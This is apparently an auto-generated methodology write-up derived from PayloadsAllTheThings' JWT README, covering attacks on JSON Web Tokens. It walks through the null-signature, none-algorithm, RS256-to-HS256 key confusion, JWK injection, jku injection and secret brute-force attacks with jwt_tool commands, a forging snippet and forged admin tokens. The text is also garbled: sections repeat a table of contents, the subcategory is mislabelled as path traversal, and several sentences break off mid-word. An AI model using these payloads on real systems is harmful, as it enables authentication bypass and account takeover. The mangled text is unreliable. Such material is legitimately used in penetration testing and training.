# JWT - JSON Web Token

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B811025AA65EBDB3`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: JSON Web Token/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/JSON%20Web%20Token/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools JWT Format Header Payload JWT Signature JWT Signature - Null Signature Attack (CVE-2020-28042) JWT Signature - Disclosure of a correct signature (CVE-2019-7644) JWT Signature - None Algorithm (CVE-2015-9235) JWT Signature - Key Confusion Attack RS256 to HS256 (CVE-2016-5431) JWT Signature - Key Injection Attack (CVE-2018-0114) JWT Signature - Recover Public Key From Signed JWTs JWT Secret Encode and Decode JWT with the secret Break JWT secret JWT Claims JWT kid Claim Misuse JWKS - jku header injection Labs References

## Concept

Tools JWT Format Header Payload JWT Signature JWT Signature - Null Signature Attack (CVE-2020-28042) JWT Signature - Disclosure of a correct signature (CVE-2019-7644) JWT Signature - None Algorithm (CVE-2015-9235) JWT Signature - Key Confusion Attack RS256 to HS256 (CVE-2016-5431) JWT Signature - Key Injection Attack (CVE-2018-0114) JWT Signature - Recover Public Key From Signed JWTs JWT Secret Encode and Decode JWT with the secret Break JWT secret JWT Claims JWT kid Claim Misuse JWKS - jku header injection Labs References

## Objective

IANA's JSON Web Token Claims

## Prerequisites

- Install: python3 -m pip install termcolor cprint pycryptodomex requests

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- JWT Format
- Header
- Payload
- JWT Signature - Null Signature Attack (CVE-2020-28042)

## Tools

python, file, hashcat, john, openssl, docker

## Phases

### analysis: JWT Format

JSON Web Token : <REDACTED_SECRET> Example : eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFtYXppbmcgSGF4eDByIiwiZXhwIjoiMTQ2NjI3MDcyMiIsImFkbWluIjp0cnVlfQ.UL9Pz5HbaMdZCV9cS9OcpccjrlkcmLovL2A2aiKiAOY Where we can split it into 3 components separated by a dot.

```bash
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9        # header
eyJzdWIiOiIxMjM0[...]kbWluIjp0cnVlfQ        # payload
UL9Pz5HbaMdZCV9cS9OcpccjrlkcmLovL2A2aiKiAOY # signature
```

### analysis: Header

Registered header parameter names defined in JSON Web Signature (JWS) RFC. The most basic JWT header is the following JSON. Other parameters are registered in the RFC. Default algorithm is "HS256" (HMAC SHA256 symmetric encryption). "RS256" is used for asymmetric purposes (RSA asymmetric encryption and private key signature). Inject headers with ticarpi/jwt_tool: python3 jwt_tool.py JWT_HERE -I -hc header1 -hv testval1 -hc header2 -hv testval2

Documented artifact:
{
    "typ": "JWT",
    "alg": "HS256"
}

### analysis: Payload

Claims are the predefined keys and their values: iss: issuer of the token exp: the expiration timestamp (reject tokens which have expired). Note: as defined in the spec, this must be in seconds. iat: The time the JWT was issued. Can be used to determine the age of the JWT nbf: "not before" is a future time when the token will become active. jti: unique identifier for the JWT. Used to prevent the JWT from being re-used or replayed. sub: subject of the token (rarely used) aud: audience of the toke

Documented artifact:
{
    "sub":"1234567890",
    "name":"Amazing Haxx0r",
    "exp":"1466270722",
    "admin":true
}

### exploitation: JWT Signature - Null Signature Attack (CVE-2020-28042)

Send a JWT with HS256 algorithm without a signature like eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ. Exploit: Deconstructed:

```bash
python3 jwt_tool.py JWT_HERE -X n
```

**Expected:** {"alg":"HS256","typ":"JWT"}.
{"sub":"1234567890","name":"John Doe","iat":1516239022}

### analysis: JWT Signature - Disclosure of a correct signature (CVE-2019-7644)

Send a JWT with an incorrect signature, the endpoint might respond with an error disclosing the correct one. jwt-dotnet/jwt: Critical Security Fix Required: You disclose the correct signature with each SignatureVerificationException... #61 CVE-2019-7644: Security Vulnerability in Auth0-WCF-Service-JWT

```bash
Invalid signature. Expected SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c got 9twuPVu9Wj3PBneGw1ctrf3knr7RX12v-UwocfLhXIs
Invalid signature. Expected 8Qh5lJ5gSaQylkSdaCIDBoOqKzhoJ0Nutkkap8RgB1Y= got 8Qh5lJ5gSaQylkSdaCIDBoOqKzhoJ0Nutkkap8RgBOo=
```

### exploitation: JWT Signature - Key Confusion Attack RS256 to HS256 (CVE-2016-5431)

If a server’s code is expecting a token with "alg" set to RSA, but receives a token with "alg" set to HMAC, it may inadvertently use the public key as the HMAC symmetric key when verifying the signature. Because the public key can sometimes be obtained by the attacker, the attacker can modify the algorithm in the header to HS256 and then use the RSA public key to sign the data. When the applications use the same RSA key pair as their TLS web server: openssl s_client -connect example.com:443 | op

```python
import jwt
public = open('public.pem', 'r').read()
print public
print jwt.encode({"data":"test"}, key=public, algorithm='HS256')
```

**Expected:** return this error jwt.

### exploitation: JWT Signature - Key Injection Attack (CVE-2018-0114)

A vulnerability in the Cisco node-jose open source library before 0.11.0 could allow an unauthenticated, remote attacker to re-sign tokens using a key that is embedded within the token. The vulnerability is due to node-jose following the JSON Web Signature (JWS) standard for JSON Web Tokens (JWTs). This standard specifies that a JSON Web Key (JWK) representing a public key can be embedded within the header of a JWS. This public key is then trusted for verification. An attacker could exploit this

**Expected:** {
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "kid": "jwt_tool",
    "use": "sig",
    "e": "AQAB",
    "n": "uKBGiwYqpqPzbK6_fyEp71H3oWqYXnGJk9TG3y9K_uYhlGkJHmMSkm78PWSiZzVh7Zj0SFJuNFtGcuyQ9VoZ3m3AGJ6pJ5PiUDDHLbtyZ9xgJHPdI_gkGTmT02Rfu9MifP-xz2ZRvvgsWzTPkiPn-_cFHKtzQ4b8T3w1vswTaIS8bjgQ2GBqp0hHzTBGN26zIU08WClQ1Gq4LsKgNKTjdYLsf0e9tdDt8Pe5-KKWjmnlhekzp_nnb4C2DMpEc1iVDmdHV2_DOpf-kH_1nyuCS9_MnJptF1NDtL_lLUyjyWiLzvLYUshAyAW6KORpGvo2wJa2SlzVtzVPmfgGW7Chpw"
  }
}.
{"login":"admin"}.
[Signed with new Private key; Public key injected]

### exploitation: JWT Signature - Recover Public Key From Signed JWTs

The RS256, RS384 and RS512 algorithms use RSA with PKCS#1 v1.5 padding as their signature scheme. This has the property that you can compute the public key given two different messages and accompanying signatures. SecuraBV/jws2pubkey: compute an RSA public key from two signed JWTs

```bash
docker run -it ttervoort/jws2pubkey JWS1 JWS2
docker run -it ttervoort/jws2pubkey "$(cat sample-jws/sample1.txt)" "$(cat sample-jws/sample2.txt)" | tee pubkey.jwk
Computing public key. This may take a minute...
{"kty": "RSA", "n": "sEFRQzskiSOrUYiaWAPUMF66YOxWymrbf6PQqnCdnUla8PwI4KDVJ2XgNGg9XOdc-jRICmpsLVBqW4bag8eIh35PClTwYiHzV5cbyW6W5hXp747DQWan5lIzoXAmfe3Ydw65cXnanjAxz8vqgOZP2ptacwxyUPKqvM4ehyaapqxkBbSmhba6160PEMAr4d1xtRJx6jCYwQRBBvZIRRXlLe9hrohkblSrih8MdvHWYyd40khrPU9B2G_PHZecifKiMcXrv7IDaXH-H_NbS7jT5eoNb9xG8K_j7Hc9mFHI7IED71CNkg9RlxuHwELZ6q-9zzyCCcS426SfvTCjnX0hrQ", "e": "AQAB"}
```

### analysis: JWT tool

First, bruteforce the "secret" key used to compute the signature using ticarpi/jwt_tool Then edit the field inside the JSON Web Token. Finally, finish the token by signing it with the previously retrieved "secret" key. Recon: python3 jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ.aqNCvShlNT9jBFTPBpHDbt2gBB1MyHiisSDdp8SQvgw Scanning: python3 jwt_tool.py -t https://www.ticarpi.com/ -rc "jwt=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ.bsSwqj2c2uI9n7-

```bash
python3 -m pip install termcolor cprint pycryptodomex requests
python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6InVzZXIiLCJpYXQiOjE1MTYyMzkwMjJ9.1rtMXfvHSjWuH6vXBCaLLJiBghzVrLJpAQ6Dl5qD4YI -d /tmp/wordlist -C
```

**Expected:** Current value of role is: user
Please enter new value and hit ENTER
> admin
[1] sub = 1234567890
[2] role = admin
[3] iat = 1516239022
[0] Continue to next step

Please select a field number (or 0 to Continue):
> 0
...
Token Signing:
[1] Sign token with known key
[2] Strip signature from token vulnerable to CVE-2015-2951
[3] Sign with Public Key bypass vulnerability
[4] Sign token with key file

Please select an option from above (1-4):
> 1

Please enter the known key:
> secret

Please enter the key length:
[1] HMAC-SHA256
[2] HMAC-SHA384
[3] HMAC-SHA512
> 1

Your new forged token:
[+] URL safe: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNTE2MjM5MDIyfQ.xbUXlOQClkhXEreWmB3da_xtBsT0Kjw7truyhDwF5Ic
[+] Standard: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNTE2MjM5MDIyfQ.xbUXlOQClkhXEreWmB3da/xtBsT0Kjw7truyhDwF5Ic

### analysis: JWT kid Claim Misuse

The "kid" (key ID) claim in a JSON Web Token (JWT) is an optional header parameter that is used to indicate the identifier of the cryptographic key that was used to sign or encrypt the JWT. It is important to note that the key identifier itself does not provide any security benefits, but rather it enables the recipient to locate the key that is needed to verify the integrity of the JWT. Example #1 : Local file { "alg": "HS256", "typ": "JWT", "kid": "/root/res/keys/secret.key" } Example #2 : Remo

```js
// Example for HS256
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  your-256-bit-secret-from-secret.key
)
```

### exploitation: JWKS - jku header injection

"jku" header value points to the URL of the JWKS file. By replacing the "jku" URL with an attacker-controlled URL containing the Public Key, an attacker can use the paired Private Key to sign the token and let the service retrieve the malicious Public Key and verify the token. It is sometimes exposed publicly via a standard endpoint: /jwks.json /.well-known/jwks.json /openid/connect/jwks.json /api/keys /api/v1/keys /{tenant}/oauth2/v1/certs You should create your own key pair for this attack and

Documented artifact:
{
    "keys": [
        {
            "kid": "beaefa6f-8a50-42b9-805a-0ab63c3acc54",
            "kty": "RSA",
            "e": "AQAB",
            "n": "nJB2vtCIXwO8DN[...]lu91RySUTn0wqzBAm-aQ"
        }
    ]
}

**Expected:** {"typ":"JWT","alg":"RS256", "jku":"https://example.com/jwks.json", "kid":"id_of_jwks"}.
{"login":"admin"}.
[Signed with new Private key; Public key exported]

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `JSON Web Token/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/JSON%20Web%20Token/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
